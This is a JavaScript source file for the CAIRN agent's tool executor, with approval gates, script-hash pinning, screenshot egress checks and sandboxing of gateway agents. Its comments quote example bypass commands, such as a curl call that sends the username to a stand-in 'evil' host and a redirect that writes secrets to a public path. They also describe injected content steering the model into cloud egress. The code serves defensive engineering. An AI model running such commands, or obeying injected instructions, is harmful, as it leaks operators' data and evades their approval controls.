/**
 * executor.js
 * -----------
 * CAIRN native tool executor.
 * Handles all tool invocations for the native tool registry.
 * Gateway tools (OpenClaw/MCP) are dispatched separately via toolRegistry.js.
 *
 * Tool modules:
 * fileops.js   — read_file, write_file, append_file, list_directory
 * todo.js      — todo_add, todo_list, todo_complete, todo_remove
 * skills.js    — save_skill, list_skills, get_skill, search_skills
 * search.js    — search_web, web_extract
 * scheduler.js — schedule_task, list_schedules, remove_schedule
 */

import { noteRanIn } from '../src/trust/callRecord.js';
import { exec, execFile } from 'child_process';
import path from 'path';
import fs from 'fs/promises';
import crypto from 'crypto';
import notifier from 'node-notifier';
import clipboardy from 'clipboardy';

function tempSuffix() {
    return crypto.randomBytes(4).toString('hex');
}

// ── Tool Module Imports ───────────────────────────────────────────────────────
import { readFile, writeFile, appendFile, listDirectory } from './fileops.js';
import { todoAdd, todoList, todoComplete, todoRemove } from './todo.js';
import { saveSkill, listSkills, getSkill, searchSkills } from './skills.js';
import { searchWeb, extractWebPage } from './search.js';
import { scheduleTask, listSchedules, removeSchedule } from './scheduler.js';
import { calendarQuery, calendarCreateEvent } from './calendar.js';
import { noteRefusal } from '../src/trust/refusalNote.js';
import { logAudit } from '../src/utils/audit.js';
import { childEnv } from '../src/security/childEnv.js';

// ── Core Imports ──────────────────────────────────────────────────────────────────────────────────
import { ROOT_DIR, VAULT_DIR, PORT, AGENT_NAME, DEFAULT_CLOUD_MODEL } from '../config/index.js';
import { manageMemoryAction } from '../src/memory/index.js';
import { searchEpisodes, getRecent, formatEpisodesForPrompt } from '../src/memory/episodic.js';
import { MEMORY_RESULT_MARKER } from '../src/memory/memoryMarker.js';
import { searchKnowledge, formatKnowledgeForPrompt } from '../src/memory/semantic.js';
import { traverse, formatTraversalForPrompt, rememberRelation, rememberEntity } from '../src/memory/graph.js';
import { getPcDiagnostics } from '../src/hardware/system.js';
import { getVaultIndex } from '../src/vault/vaultIndex.js';
import { startDaemon, describeExitCode, SETTLE_MS } from '../src/daemon/manager.js';
import { resolvePersistence } from '../src/orchestrator/turnIntent.js';
import { runStrixAudit, verifyAndRepairCode } from '../src/forge/verifier.js';
import {
    scanCodeAtlas,
    formatScanForPrompt,
    searchCodeAtlas,
    formatSearchResultsForPrompt,
    getCodeAtlasOverview,
    formatOverviewForPrompt,
    getCodeDependencies,
    formatDependenciesForPrompt,
    setCodeFilePurpose,
    formatSetPurposeForPrompt,
} from '../src/forge/codeAtlas.js';

/**
 * The verification result from the most recent save_script call.
 *
 * A tool returns a string, so a structured result has nowhere else to go. The
 * turn finaliser consumes this when it has no verification of its own — which is
 * exactly the agent-tool-call case that had no verification at all before.
 * Consumed (not merely read) so a later turn cannot render a stale grade as if it
 * were its own.
 */
let lastSaveVerification = null;
export function consumeLastSaveVerification() {
    const v = lastSaveVerification;
    lastSaveVerification = null;
    return v;
}
import { isToolApproved } from '../src/gateway/toolRegistry.js';
import { getLocale, getTimeZone } from '../src/utils/locale.js';
import { detectLanguage, extensionFor, knownScriptExtensions } from '../src/forge/detectLanguage.js';
import { extractGeneratedCode, isToolCallEnvelope, describeOwnMachinery } from '../src/agents/extractCode.js';

// ── Stateful Puppeteer Browser Session ───────────────────────────────────────
let globalBrowser = null;
let globalPage = null;

// ── Helpers ───────────────────────────────────────────────────────────────────

async function fileExists(filePath) {
    try {
        await fs.access(filePath);
        return true;
    } catch {
        return false;
    }
}

// In-memory cache for approved commands — eliminates per-call disk reads
let _approvedCommandsCache = null;

async function getApprovedCommands() {
    if (_approvedCommandsCache !== null) return _approvedCommandsCache;
    const vaultDir = VAULT_DIR;
    if (!(await fileExists(vaultDir))) await fs.mkdir(vaultDir, { recursive: true });
    const whitelistPath = path.join(vaultDir, 'approved_commands.json');
    if (await fileExists(whitelistPath)) {
        try {
            _approvedCommandsCache = JSON.parse(await fs.readFile(whitelistPath, 'utf8'));
            return _approvedCommandsCache;
        } catch {
            _approvedCommandsCache = [];
        }
    } else {
        _approvedCommandsCache = [];
    }
    return _approvedCommandsCache;
}

export async function addApprovedCommand(command) {
    const whitelistPath = path.join(VAULT_DIR, 'approved_commands.json');
    const cmds = await getApprovedCommands();
    if (!cmds.includes(command)) {
        cmds.push(command);
        // Update in-memory first, flush to disk asynchronously
        _approvedCommandsCache = cmds;
        fs.writeFile(whitelistPath, JSON.stringify(cmds, null, 2), 'utf8').catch(() => {});
    }
}

// ── A SCRIPT'S APPROVAL IS BOUND TO WHAT IT SAYS, NOT WHAT IT IS CALLED ─────────
//
// docs/CLAIMS.md: "Unattended scripts run only if registered and unmodified".
// Found false 2026-09-21. The row cited a SHA-256 manifest in
// src/security/scriptIntegrity.js (since removed), checked by a cron that
// nothing ever called.
// The unattended path that runs -- a schedule firing run_saved_script, or a
// daemon -- approved a script by its NAME. Once approved-always, the file could
// be edited and would keep running on its timer with no one asked again.
//
// Now the approval list still holds the name (it is what the operator saw), and
// a pin beside it holds the SHA-256 of the content they approved. A script whose
// content no longer matches its pin is asked about again -- and with nobody to
// ask, as on every schedule, it is refused.
//
// Approvals from before pins existed carry none. The first run after upgrade
// pins whatever is there then, once, and records that it did: refusing every
// existing scheduled monitor on upgrade would break exactly the setups this
// protects, and a pin taken now still stops every edit after it. The window it
// cannot close is an edit made BEFORE the upgrade, and that is recorded rather
// than hidden.
//
// execute_command does not use this. Its approved string IS the thing that runs,
// so matching the text is already matching the content.
//
// Residual, stated: the hash is of the content read here, and the file is then
// executed by path. An edit in the milliseconds between is not caught. Closing
// that means executing the bytes that were hashed, which is a larger change.

let _scriptPinsCache = null;
// ABSENT and UNREADABLE are different facts, and only one of them is an upgrade.
// No pins file is a vault from 2.10.7 or earlier: pin on first run. A pins file
// that exists and cannot be read is not evidence that nothing was pinned -- and
// treating it as empty would re-pin whatever each script now contains, which is
// failing OPEN on exactly the edit this exists to catch. It fails closed.
let _scriptPinsUnreadable = false;

function scriptPinsPath() {
    return path.join(VAULT_DIR, 'approved_script_pins.json');
}

async function getScriptPins() {
    if (_scriptPinsCache !== null) return _scriptPinsCache;
    _scriptPinsCache = {};
    let raw;
    try {
        raw = await fs.readFile(scriptPinsPath(), 'utf8');
    } catch (e) {
        if (e?.code !== 'ENOENT') _scriptPinsUnreadable = true;
        return _scriptPinsCache;
    }
    try {
        const parsed = JSON.parse(raw);
        if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) _scriptPinsCache = parsed;
        else _scriptPinsUnreadable = true;
    } catch {
        _scriptPinsUnreadable = true;
    }
    return _scriptPinsCache;
}

/** Test seam: forget what was read, so a suite can present a different file. */
export function __resetScriptPinsForTests() {
    _scriptPinsCache = null;
    _scriptPinsUnreadable = false;
}

async function pinScript(commandStr, hash) {
    const pins = await getScriptPins();
    // Never overwrite a pins file that could not be read: doing so would wipe
    // every other script's pin, and each would then re-pin on its next run.
    if (_scriptPinsUnreadable) return;
    pins[commandStr] = hash;
    _scriptPinsCache = pins;
    // Awaited, unlike the approval list's flush: a pin that did not land would
    // be re-taken on the next run from whatever the file then contains.
    await fs.writeFile(scriptPinsPath(), JSON.stringify(pins, null, 2), 'utf8');
}

function contentHash(text) {
    return crypto.createHash('sha256').update(String(text), 'utf8').digest('hex');
}

/**
 * May this script run without asking -- by name AND by content?
 * @returns {Promise<{approved: boolean, reason?: string, pinnedNow?: boolean}>}
 */
export async function checkScriptApproval(commandStr, content, sessionId = null) {
    if (!(await getApprovedCommands()).includes(commandStr))
        return { approved: false, reason: 'not_approved' };

    const hash = contentHash(content);
    const pinned = (await getScriptPins())[commandStr];

    if (_scriptPinsUnreadable) {
        logAudit(
            sessionId,
            'CAIRN',
            'SCRIPT_PINS_UNREADABLE',
            `${scriptPinsPath()} exists but could not be read, so what '${commandStr}' was approved as ` +
                `cannot be established. It will not run unattended until the file is readable again.`,
            { command: commandStr },
        );
        return { approved: false, reason: 'pins_unreadable' };
    }

    if (!pinned) {
        await pinScript(commandStr, hash);
        logAudit(
            sessionId,
            'CAIRN',
            'SCRIPT_APPROVAL_PINNED',
            `'${commandStr}' was approved before approvals were bound to content. Its current content ` +
                `(sha256 ${hash.slice(0, 12)}) is now pinned; any later edit will be asked about again.`,
            { command: commandStr, sha256: hash },
        );
        return { approved: true, pinnedNow: true };
    }
    if (pinned === hash) return { approved: true };

    logAudit(
        sessionId,
        'CAIRN',
        'SCRIPT_CHANGED_SINCE_APPROVAL',
        `'${commandStr}' has changed since it was approved (approved sha256 ${pinned.slice(0, 12)}, ` +
            `now ${hash.slice(0, 12)}). It will not run on the old approval.`,
        { command: commandStr, approved: pinned, current: hash },
    );
    return { approved: false, reason: 'content_changed' };
}

/** Record an approve-always for a script: its name, and the content approved. */
async function approveScriptAlways(commandStr, content) {
    await addApprovedCommand(commandStr);
    await pinScript(commandStr, contentHash(content));
}

/** Safe math evaluator — uses Function() with a locked-down scope */
function safeCalculate(expression) {
    const safeExpr = expression
        .replace(/\^/g, '**') // support ^ as power operator
        .replace(/[^0-9+\-*/().,% sqrtabcdefinlogtanrpiEe]/g, ''); // strip unsafe chars

    // `Function` here is deliberate and the expression above is stripped to a
    // maths-only character set before it gets anywhere near it.
    //
    // This was an `eslint-disable-next-line no-new-func` directive, written when
    // the repository had no ESLint at all. `no-new-func` is not among the rules
    // this project enables (see eslint.config.mjs — there is exactly one), so
    // the directive suppressed nothing and `reportUnusedDisableDirectives`
    // correctly called it out. The INTENT was worth keeping and the dead
    // directive was not: a suppression that never had a defect to suppress is
    // the same shape check:orphans refuses in a baseline.
    const result = Function(
        '"use strict";' +
            'const {abs,ceil,floor,round,sqrt,cbrt,pow,log,log2,log10,exp,' +
            'sin,cos,tan,asin,acos,atan,atan2,min,max,sign,PI,E,hypot,trunc} = Math;' +
            `return (${safeExpr});`,
    )();
    return result;
}

// ─────────────────────────────────────────────────────────────────────────────

// ── APPROVAL GATE: DEFAULT-DENY ─────────────────────────────────────────────

const READ_ONLY_TOOLS = new Set([
    'get_vault_index',
    'list_scripts',
    'list_skills',
    'get_skill',
    'search_skills',
    'todo_list',
    'read_file',
    'list_directory',
    'get_pc_diagnostics',
    'get_clipboard',
    'calculate',
    'get_datetime',
    'search_memory',
    'search_web',
    'web_extract',
    'browser_extract',
    'browser_screenshot',
    'browser_wait',
    'list_schedules',
    'calendar_query',
    'needs_clarification',
    'get_graph',
    'run_strix_audit',
    'check_prerequisites',
    // Reports CAIRN's own configuration. Reads only; changes nothing.
    'cairn_status',
    // Pure queries against an already-built code atlas index — no filesystem
    // write, no memory.db write, same class as read_file/list_directory.
    'code_atlas_search',
    'code_atlas_overview',
    'code_atlas_dependencies',
]);

const LOW_RISK_AUTO_TOOLS = new Set([
    'save_skill',
    'todo_add',
    'todo_complete',
    'todo_remove',
    'set_clipboard',
    'manage_memory',
    'desktop_notify',
    'voice_alert',
    'post_event',
    // Reports candidate model changes and applies none of them. The only state it
    // writes is its own "last run" timestamp, so the blast radius of an unwanted
    // run is a few seconds of network lookup — not worth an approval prompt.
    'run_fleet_assessment',
    // Both write only to CAIRN's own memory.db (never to the scanned
    // repository itself) — the same "writes its own internal state, bounded
    // blast radius" bar manage_memory already sets above.
    'code_atlas_scan',
    'code_atlas_set_purpose',
]);

/**
 * Deliberately NOT auto-approved: `activate_licence`.
 *
 * It is tempting to treat it as low risk, because the operator supplying their own
 * key has plainly consented. But the router does not only see operator text — it
 * also sees fetched web pages, file contents and tool output, any of which can
 * contain an instruction-shaped string. A licence key that arrives from search
 * results rather than from the person is exactly the case an approval prompt
 * exists to catch, and the operator confirming a key they just pasted costs one
 * click. Consent has to be established at the point of execution, not inferred
 * from the fact that the request was phrased as though it came from the user.
 */

// Exported so the orchestrator's routing guard (src/orchestrator/index.js,
// #guardAgainstSilentRepeat) can recognise the same set without keeping its
// own copy — two lists naming the same tools is exactly how a future addition
// here silently never reaches the other one.
export const SELF_GATED_TOOLS = new Set([
    'execute_command',
    'run_saved_script',
    'run_daemon_script',
    'run_python_sandbox',
    'manage_secrets',
    // Sends a screenshot to a cloud model. It gates itself on the egress
    // decision, which asks the precise question -- see gateScreenEgress().
    'desktop_screenshot_analyze',
]);

/**
 * The default-deny gate. Called once, at the very top of executeTool, before
 * any tool-specific implementation runs.
 */
/**
 * The egress decision for a tool that sends a screenshot to a cloud model.
 * Returns null to proceed, or the refusal to return to the model.
 *
 * ── THESE WERE FILED AS READS, AND NOTHING GATED WHAT THEY SENT ─────────────
 * Found 2026-09-21 while evidencing "Memory recall cannot reach the cloud
 * ungoverned". `desktop_screenshot_analyze` captures the operator's whole
 * desktop and sends it to Google. It sat in READ_ONLY_TOOLS, so the
 * approval gate returned before asking anyone, and both called the Gemini SDK
 * directly, so the egress gate never saw them. The governance gate classified
 * them as READ. In 2.10.7 a model turn -- including one steered by content it
 * had been asked to read -- could put the operator's screen in a request to a
 * cloud provider with no prompt, no egress policy and no corporate rule
 * applied. Only installs with a cloud key configured were exposed.
 *
 * Now: the egress gate classifies the send as `screen_content`, which the
 * default cloud policy ASKS about and which any policy that does not list it
 * refuses (unlisted tags are default-deny). The PROMPT is the payload, so a
 * secret-like string in it is refused like any other egress -- the prompt was
 * a text channel off the machine in its own right.
 *
 * Called BEFORE the screen is captured. Capturing a screen that is about to be
 * refused, and broadcasting it, would be a side effect of a denied request.
 */
// Exported for tests: the tool refuses on platform before the gate off Windows,
// so CI can only prove the decision by calling it directly.
export async function gateScreenEgress(name, prompt, broadcastMsg, sessionId) {
    const { checkEgress } = await import('../src/trust/egressGate.js');
    const egress = await checkEgress({
        payload: String(prompt || ''),
        boundary: 'cloud',
        pillar: 'CAIRN',
        purpose: 'vision',
        hints: { includesScreenContent: true },
    });

    // `=== true`: 'ask' is truthy, and treating it as an allow is the
    // second-order trap cloud_adapter.js records.
    if (egress.allowed === true) return null;

    if (egress.allowed === 'ask') {
        const { requestApproval } = await import('../src/api/approvals.js');
        const decision = await requestApproval(
            name,
            {
                sends: 'a screenshot, to a cloud model, for analysis',
                prompt: String(prompt || '').slice(0, 300),
            },
            'native_exec',
            'terminal',
            broadcastMsg,
            sessionId,
        );
        if (decision !== 'deny') return null;
        return `EGRESS REFUSED: '${name}' would send a screenshot to a cloud model, and that was not approved. Nothing was captured or sent.`;
    }

    logAudit(
        sessionId,
        'CAIRN',
        'EGRESS_DENIED',
        `'${name}' was refused by the egress gate: ${egress.reason}`,
        {
            tool: name,
            tags: egress.tags,
        },
    );
    return `EGRESS BLOCKED: '${name}' would send a screenshot to a cloud model, and the egress policy refuses it: ${egress.reason}. Nothing was captured or sent.`;
}

async function enforceDefaultApprovalGate(name, args, broadcastMsg, sessionId) {
    if (READ_ONLY_TOOLS.has(name) || LOW_RISK_AUTO_TOOLS.has(name) || SELF_GATED_TOOLS.has(name)) {
        return null; // proceed
    }

    // ── "APPROVE ALWAYS" NOW ACTUALLY MEANS ALWAYS ───────────────────────────
    // This gate never consulted the whitelist and never recorded the decision:
    // `approve_always` was compared only against 'deny', so it behaved exactly
    // like `approve_once` and the user was re-prompted for the same tool for ever.
    //
    // A control that offers a choice and then ignores it is worse than not
    // offering it — the user reasonably believes they have configured something,
    // and the repeated prompting reads as the product being broken. (It also
    // trains people to click through approval dialogs, which is the opposite of
    // what an approval gate is for.)
    if (await isToolApproved(name)) return null;

    const { requestApproval } = await import('../src/api/approvals.js');
    const decision = await requestApproval(name, args, 'native_exec', 'terminal', broadcastMsg, sessionId);

    if (decision === 'deny') {
        return `SECURITY BLOCK: User denied permission to run '${name}'.`;
    }

    if (decision === 'approve_always') {
        const { approveToolForever } = await import('../src/gateway/toolRegistry.js');
        await approveToolForever(name);
        if (broadcastMsg) {
            broadcastMsg({
                type: 'log',
                message: `[WHITELIST] '${name}' approved for autonomous use — you will not be asked again.`,
            });
        }
    }
    return null; // approved
}

/**
 * What did the process actually SAY when it failed?
 *
 * Both routes here reported `${stderr || err.message}`, and that `||` is the
 * defect described at length in `src/forge/verifier.js` (`runProc`). Node's
 * `execFile` error message for a non-zero exit is
 * `Command failed: <the entire command line>` — an account of the invocation,
 * written by Node, containing nothing about what went wrong. It is reached only
 * when stderr is empty, which is exactly when there is nothing to report.
 *
 * A PowerShell script that writes its own error to stdout and exits non-zero
 * therefore produced, verbatim on the operator's screen:
 *
 *   Script failed: Command failed: powershell.exe -NoProfile -NonInteractive
 *   -ExecutionPolicy Bypass -File C:\...\vault\scripts\monitor_downloads.ps1
 *
 * — a sentence that reads as a diagnosis, names the operator's own script, and
 * says only that a command which failed was run. stdout was never consulted.
 *
 * So: both streams, and when neither carried anything, say THAT rather than
 * echoing Node's command line. The exit code is the only fact available at that
 * point and it is reported as the only fact available.
 */
export function describeProcessFailure(err, stdout, stderr) {
    const said = [String(stderr || '').trim(), String(stdout || '').trim()].filter(Boolean).join('\n');
    if (said) return said;
    const code = typeof err?.code === 'number' ? err.code : null;
    if (err?.killed || err?.signal)
        return `it was terminated after ${err.signal || 'a timeout'} without printing anything.`;
    return (
        `it exited with code ${code ?? 'unknown'} and printed nothing on either stdout or stderr, ` +
        `so there is no diagnostic to report.`
    );
}

/**
 * Was this a failure of the script, or of the machine it was asked to run on?
 *
 * These have completely different remedies and only one of them is the operator's
 * problem. Returning `null` means "no environmental cause identified" — the caller
 * then reports the underlying error as-is rather than inventing an explanation.
 */
export function classifyEnvironmentFailure(err, stderr, bin) {
    const text = String(stderr || err?.message || '');

    if (err?.code === 'ENOENT') {
        return (
            `EXECUTION BLOCKED BY ENVIRONMENT: "${bin}" is not installed or not on PATH, so the script was never started. ` +
            `Nothing about the script itself has been established — this is not evidence that it is faulty.`
        );
    }
    if (/execution of scripts is disabled|running scripts is disabled|UnauthorizedAccess/i.test(text)) {
        return (
            `EXECUTION BLOCKED BY ENVIRONMENT: PowerShell's execution policy refused to load the script, so it never ran. ` +
            `The script itself was not evaluated. Run "Get-ExecutionPolicy -List" to see the effective policy; ` +
            `an AppLocker, WDAC or Group Policy rule can enforce this even when CAIRN requests a process-scoped bypass.`
        );
    }
    if (err?.killed || err?.signal === 'SIGTERM' || /ETIMEDOUT/i.test(String(err?.code))) {
        return (
            `EXECUTION TIMED OUT: the script was still running after 30s and was terminated. ` +
            `It may be waiting on input, or simply be long-running. This is not the same as failing — ` +
            `partial side effects may already have occurred.`
        );
    }
    if (/Access is denied|EACCES|EPERM|requires elevation|Administrator/i.test(text)) {
        return (
            `EXECUTION BLOCKED BY PERMISSIONS: the script was refused access by Windows. ` +
            `Many system-monitoring counters and service queries require an elevated session. ` +
            `The script logic was not shown to be wrong.`
        );
    }
    return null;
}

/**
 * Tools that reach the host when they run.
 *
 * ADR-0018 §3, v3 B5 T2. An agent arriving through the MCP gateway never runs
 * any of these on the machine — `hostExecutionForInboundAgent` below either
 * routes the call into a sandbox or refuses it, and there is no third branch.
 *
 * A set rather than a check inside each tool, because the property has to hold
 * for tools nobody has written yet: adding one to this list is a data change,
 * and forgetting to is visible in the diff of the list.
 */
export const HOST_EXECUTION_TOOLS = new Set([
    'execute_command',
    'run_saved_script',
    'run_daemon_script',
    'open_application',
]);

/**
 * Verbs whose plain invocation reads and does not change anything.
 *
 * Hoisted to module scope on 2026-09-04 with the predicate below. It lived
 * inside a 200-line branch, which is part of why the gap the predicate now
 * closes survived a fix aimed at the same shortcut: neither could be driven.
 */
const READ_ONLY_PREFIXES = [
    'ipconfig',
    'ping',
    'dir',
    'ls',
    'echo',
    'whoami',
    'get-',
    'systeminfo',
    'netstat',
    'tasklist',
    'tree',
];

/**
 * Is this command ONE invocation of a read-only verb, with no effect beyond reading?
 *
 * Exported so it can be attacked directly. It had no seam until 2026-09-04, and
 * that is part of what let the gap below survive: a security-critical predicate
 * buried inside a long branch is one nobody can drive.
 *
 * ── TWO AXES, AND THE FIRST FIX CLOSED ONLY ONE ─────────────────────────────
 *
 * **Compounding** — HANDOVER §34 finding 01. `startsWith(prefix)` was applied to
 * the whole string, so anything beginning with a read-only word skipped the
 * approval prompt however much followed it:
 *
 *     echo hello; Start-Process notepad.exe            -> no prompt
 *     echo hi && curl http://evil/x?d=$env:USERNAME    -> no prompt
 *
 * The fix asked *is this ONE invocation*, because any separator that lets a
 * second command follow breaks that. Correct, and incomplete.
 *
 * **Effect** — found by the adversarial review of 2026-09-04. Redirection is not
 * a separator; it is a side effect of a single invocation, so a test built to
 * find separators never saw it:
 *
 *     echo pwned > <path>                     arbitrary file write
 *     dir 2> <path>                           write via stderr redirection
 *     Get-Content secrets > <public path>     READ A SECRET AND WRITE IT
 *                                             SOMEWHERE WORLD-READABLE
 *
 * The third is the one that matters: exfiltration to disk built entirely from
 * verbs this function was certifying as harmless. **A read-only VERB is not a
 * read-only COMMAND**, and that is the distinction the first fix did not draw.
 *
 * ── CONSERVATIVE BY CONSTRUCTION, IN BOTH DIRECTIONS ────────────────────────
 *
 * A command containing a disqualifying character is not REFUSED — it takes the
 * ordinary path and asks the operator. The cost of a false positive is one
 * prompt, which is why `>` inside a quoted string being disqualified is
 * acceptable, and why parsing PowerShell to decide properly would not be: a
 * parser that is wrong once is a bypass, and this list being wrong once is a
 * prompt.
 */
export function commandIsReadOnlyInvocation(commandStr) {
    const cmd = String(commandStr ?? '');

    // Separators: a SECOND command may follow. §34.
    const COMPOUNDING = /[;&|`\n\r]|\$\(|&&|\|\||\bthen\b|\bdo\b/i;

    // Effects: this ONE command writes. Adversarial review, 2026-09-04.
    // `<` is disqualified alongside the writes deliberately. It is not an
    // effect, but a command taking scripted input is not the plain invocation
    // this function certifies, and the cost of saying so is a prompt.
    const EFFECTFUL = /[<>]/;

    if (COMPOUNDING.test(cmd) || EFFECTFUL.test(cmd)) return false;

    const c = cmd.toLowerCase().trimStart();
    return READ_ONLY_PREFIXES.some((prefix) => {
        if (!c.startsWith(prefix)) return false;
        // The prefix must be the whole verb, not the start of a longer one:
        // `getting-started.ps1` is not `get-`, and `dirwatcher` is not `dir`.
        // `get-` deliberately ends in a hyphen, so the character after it may be
        // part of the cmdlet name.
        if (prefix.endsWith('-')) return true;
        const next = c.charAt(prefix.length);
        return next === '' || next === ' ' || next === '\t';
    });
}

/**
 * Where the last inbound call actually ran, for the caller's structured metadata.
 *
 * ── WHY A DRAINED NOTE AND NOT A STRING MATCH (ADR-0019 §4, v3 C3) ──────────
 *
 * §4 requires the disclosure to travel in `_meta` as well as in the text, so a
 * client can BRANCH on where a command ran rather than parse an English sentence
 * for it. The tempting implementation is for the gateway to match the
 * `[SANDBOXED — …]` prefix it already returns — and that is the defect this
 * codebase has just spent two days removing from `inboundResult.js`: a
 * classifier that reads prose stops recognising it the moment somebody improves
 * the wording, silently.
 *
 * So the fact is recorded where it is KNOWN and drained where it is reported.
 * This is the `noteAdvisoryViolation` / `consumeAdvisoryNotes` pattern, which
 * exists in this codebase for exactly this shape of problem.
 *
 * **Cleared on read AND at entry.** A note left by a call that was never drained
 * — an error path, a caller that does not read metadata — would otherwise attach
 * itself to the next call and tell that caller its command was sandboxed when it
 * was not. That is the leak `consumeTurnRetrievals` already records, and it is
 * worse here: the false direction is reassuring.
 */
let _sandboxNote = null;

/** Record where an inbound call ran. Called only by the routing below. */
function noteSandboxRedirection(note) {
    _sandboxNote = note;
    noteRanIn(note.method);
}

/** Take and clear the note. Returns null when the last call ran normally. */
export function consumeSandboxRedirection() {
    const n = _sandboxNote;
    _sandboxNote = null;
    return n;
}

/**
 * Route or refuse an inbound agent's attempt to execute on the host.
 *
 * Returns a string to return to the caller, or `null` to proceed normally. The
 * shape is the approval gate's, so this reads as one more gate rather than as a
 * special case bolted to one tool.
 *
 * ── WHY REFUSING IS THE FALLBACK AND THE HOST IS NEVER ─────────────────────
 *
 * `runInSandbox` can report that there is no sandboxed path — no Docker, no
 * Windows Sandbox, an unsupported language. The tempting branch there is to fall
 * back to the host with a warning, and it is exactly the branch this whole item
 * exists to remove: a containment guarantee that lapses when containment is
 * unavailable is not a guarantee, it is a preference. So the failure direction is
 * a refusal that names what was missing.
 */
async function hostExecutionForInboundAgent(name, args, client, sessionId) {
    if (!client || !HOST_EXECUTION_TOOLS.has(name)) return null;

    const who = client.name ?? 'an inbound agent';

    if (name !== 'execute_command') {
        noteRefusal({ source: 'executor', code: 'DENIAL_AGENT_SCOPE_WITHHELD', tool: name });
        // No sandboxed equivalent exists for these yet, and inventing one here
        // would be guessing at their semantics. Refused, and the message says
        // that the absence is of a route rather than of a permission — those
        // have different remedies and only one of them is the operator's.
        return (
            `GOVERNANCE BLOCK: '${name}' runs on the host, and '${who}' arrived through the MCP gateway. ` +
            'ADR-0018 §3: host execution is structurally unavailable to third-party agents. There is no ' +
            `sandboxed route for '${name}', so this is refused rather than downgraded. Use execute_command, ` +
            'which is routed into a sandbox, or run this as the operator.'
        );
    }

    const commandStr = args.command || '';
    if (!commandStr.trim()) return `Error: 'execute_command' requires a command.`;

    const { runInSandbox } = await import('../src/utils/sandbox.js');
    const result = await runInSandbox(commandStr, 'powershell', {
        timeoutSeconds: 60,
        traceId: sessionId,
    });

    if (!result.sandboxed) {
        noteRefusal({ source: 'executor', code: 'DENIAL_AGENT_SCOPE_WITHHELD', tool: name });
        return (
            `GOVERNANCE BLOCK: '${who}' arrived through the MCP gateway, so this command may only run in a ` +
            `sandbox — and none was available (${result.reason || result.method}). ADR-0018 §3: host execution ` +
            'is structurally unavailable to third-party agents, so this is refused rather than run on the ' +
            'machine. Start Docker or enable Windows Sandbox, or run this as the operator.'
        );
    }

    logAudit(sessionId, 'CAIRN', 'INBOUND_EXEC_SANDBOXED', `Sandboxed a gateway command for '${who}'.`, {
        client: client.name ?? null,
        method: result.method,
        assuranceTier: result.assuranceTier,
    });

    // ADR-0019 §4: the same disclosure travels in `_meta`. Recorded here, where
    // the method is known, rather than reconstructed from the sentence below.
    noteSandboxRedirection({
        ranOnHost: false,
        method: result.method,
        assuranceTier: result.assuranceTier ?? null,
        client: client.name ?? null,
        reason: 'An agent arriving through the MCP gateway may not run commands on the host (ADR-0018 §3).',
    });

    // The containment is stated in the answer, not only in the log. An agent that
    // cannot tell it ran in a container will report the result as though it had
    // run on the machine, and so will the person reading that agent.
    return (
        `[SANDBOXED — ${result.method}] This command ran in an isolated sandbox, not on the host, because ` +
        `'${who}' arrived through the MCP gateway (ADR-0018 §3). Filesystem and network effects did not ` +
        `reach the machine.

${result.output || '(no output)'}`
    );
}

export async function executeTool(
    name,
    args,
    chatHistory,
    broadcastMsg,
    sessionId = null,
    { client = null } = {},
) {
    if (!args) args = {};

    // Normalize common LLM snake_case hallucinations
    if (args.script_name && !args.scriptName) args.scriptName = args.script_name;
    if (args.file_path && !args.filePath) args.filePath = args.file_path;

    const activeTraceId = sessionId || `native-tool-${Date.now()}_${tempSuffix()}`;
    logAudit(activeTraceId, 'agent', 'Tool Execution', `Agent invoked tool: ${name}`, { args });

    console.log(`[TOOL CALLED] ${name}`, args);

    // ── BEFORE THE APPROVAL GATE, DELIBERATELY ──────────────────────────────
    // An approval prompt is a human control and this is a structural one. Running
    // it second would mean a click could put a gateway agent on the host, which is
    // precisely what `approve_always` already does for a command string — the
    // measured hole this closes.
    // Cleared BEFORE the routing runs, not only after it is read. A note from a
    // call whose metadata nobody drained would otherwise attach to this one and
    // report a sandbox that did not happen — and that false direction is the
    // reassuring one.
    consumeSandboxRedirection();

    const inbound = await hostExecutionForInboundAgent(name, args, client, activeTraceId);
    if (inbound !== null) return inbound;

    const gateResult = await enforceDefaultApprovalGate(name, args, broadcastMsg, sessionId);
    if (gateResult !== null) return gateResult;

    // ── VAULT / SCRIPTS ───────────────────────────────────────────────────────

    if (name === 'get_vault_index') {
        const scripts = await getVaultIndex();
        if (scripts.length === 0) return 'The Automation Vault is empty. No scripts have been saved yet.';
        const list = scripts.map((s) => `- ${s.name} [${s.type}]: ${s.description}`).join('\n');
        return `Automation Vault contents (${scripts.length} script${scripts.length !== 1 ? 's' : ''}):\n${list}`;
    }

    if (name === 'save_script') {
        const scriptsDir = path.join(VAULT_DIR, 'scripts');
        if (!(await fileExists(scriptsDir))) await fs.mkdir(scriptsDir, { recursive: true });

        // Extension comes from the CODE when the caller did not supply one.
        // This appended '.ps1' to anything that was not already .ps1/.js, so a
        // Python script with no name became `untitled.ps1` — and every stage
        // downstream then believed it was PowerShell, because the filename is
        // evidence detectLanguage trusts. A3 asked for Python, got a .ps1 saved,
        // syntax-checked with powershell.exe and executed with pwsh, which
        // reported that 'range' is not a cmdlet. One defaulted extension
        // mistranslated the request through the entire trust chain.
        const nameArg = args.scriptName || args.name || args.title || '';
        let filename = path.basename(String(nameArg).trim());
        const codeForNaming = String(args.code || '');
        const detectedLang = detectLanguage(codeForNaming, { filename: filename || null }).language;

        if (!filename) filename = `untitled${extensionFor(detectedLang)}`;
        // knownScriptExtensions(), not the built-in constant: registering a
        // runtime widens this set, and a stale list here appends `.ps1` to a
        // perfectly good `.go` file — the Round 4 mistranslation, with the
        // filename then reinforcing it through every downstream stage.
        else if (!knownScriptExtensions().some((e) => filename.toLowerCase().endsWith(e))) {
            filename += extensionFor(detectedLang);
        }

        const scriptPath = path.join(scriptsDir, filename);

        // Fence stripping via the shared extractor. The previous inline regex
        // required the fence to be the whole string and had no \r handling, so
        // any preamble left the markdown IN the saved file: A3's saved script
        // began with a literal ```python line, which pwsh then reported as an
        // unrecognised cmdlet. The extractor already handles fences, CRLF and
        // surrounding prose, and is tested.
        let rawCode = String(args.code || '');
        if (rawCode.includes('```')) {
            const extracted = extractGeneratedCode(rawCode);
            if (extracted) rawCode = extracted.code;
        }
        // BOM is deliberate for .ps1 (Windows PowerShell 5.1 mis-reads UTF-8
        // without it) and WRONG anywhere else — a leading U+FEFF breaks a Python
        // shebang and is a syntax error to some parsers. Guarded by extension,
        // which is why the extension had to become correct first.
